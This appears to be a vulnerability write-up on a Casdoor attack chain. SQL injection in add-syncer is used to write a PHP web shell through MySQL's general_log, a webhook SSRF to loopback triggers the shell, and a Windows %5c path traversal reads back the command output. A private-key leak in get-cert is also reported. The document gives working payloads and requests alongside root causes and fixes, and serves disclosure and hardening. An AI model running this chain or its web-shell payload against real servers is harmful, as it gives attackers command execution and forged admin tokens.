# Casdoor: SQLi → `general_log` → webhook SSRF → LFI

**Class:** SQL injection · SSRF · LFI  
**Stack:** Casdoor, MySQL, PHP on loopback, Windows  
**Auth required:** API session (syncer / webhook)  
**Impact:** OS command on the box; output read back through the app

## Summary

`POST /api/add-syncer` concatenates `table` into SQL. The DSN had `multiStatements=true`, so that is full SQL, not an identifier bug. `general_log_file` wrote a PHP one-liner into the local web root.

The file was not reachable from the internet — PHP listened on loopback. Casdoor webhooks fire HTTP to whatever URL you set. Point the webhook at `http://127.0.0.1/...`, trigger an event, Casdoor hits its own shell. Read the output with `/static/` `..%5c` on Windows.

That loop (write → self-SSRF → LFI) is the finding. The SQLi alone is not.

## Chain

**1. SQLi via `add-syncer`**

`table` is spliced into the query. Statement separators run extra SQL. Result comes back in a user field:

```
POST /api/add-syncer
{ "table": "`user`;SET @v=(SELECT @@version);UPDATE user SET display_name=@v WHERE name=0x61646d696e;--`" }

GET /api/run-syncer?id=admin/<name>
GET /api/get-user?id=built-in/admin
→ displayName reflects @@version
```

Casdoor strips spaces in this field; `/**/` in place of spaces still parses.

**2. `general_log` file write**

`INTO OUTFILE` needs `FILE` and dies on `secure_file_priv`. `general_log` needs `SUPER` / `SYSTEM_VARIABLES_ADMIN` and takes any path:

```sql
SET GLOBAL general_log_file = 'C:\\<php-wwwroot>\\cache.php';
SET GLOBAL general_log = 'ON';
SELECT '<?php echo shell_exec($_GET[0]);';
SET GLOBAL general_log = 'OFF';
```

**3. Webhook SSRF as the trigger**

External GET to `cache.php` does not run. Create a webhook aimed at loopback, then fire an event Casdoor already implements (`add-user`):

```
POST /api/add-webhook
{
  "url": "http://127.0.0.1/cache.php?0=whoami+>+C:\\<php-wwwroot>\\out.txt",
  "events": ["add-user"]
}

POST /api/add-user
→ Casdoor requests 127.0.0.1 → PHP runs → out.txt written
```

**4. LFI with `%5c` to read it**

`/static/` blocked `../` and did not block `%5c`. On Windows that is the same traversal. Enough `..%5c` reaches a drive root, then the out file:

```
GET /static/..%5c..%5c..%5c..%5c..%5c..%5c<php-wwwroot>%5cout.txt
→ 200  <command output>
```

## Companion: `/api/get-cert` returns the RS256 private key

The JSON body included the RSA signing key. Downstream services that verify signature + claims (and ignore Casdoor’s own `jti` check) accept a forged admin JWT.

Rotate the cert. Stop returning private material from that route.

## Root cause

- Table name with no allowlist, plus `multiStatements=true`.
- App DB user can set `general_log_file`.
- Webhook URL has no loopback / RFC1918 block — the IAM box SSRs itself.
- Static handler on Windows treats `\` as a path separator and does not normalize before the root check.

## Fix

- Allowlist table names. Drop `multiStatements=true`. Least-privilege DB user.
- `general_log=OFF`. PHP not on the same host as the IAM, and not on loopback-only as a “safety” measure.
- Webhook URL allowlist; deny `127.0.0.1`, `::1`, RFC1918, link-local.
- Resolve and prefix-check paths in `/static/`; reject `%5c` and `..`.
- `/api/get-cert` never returns the private key.
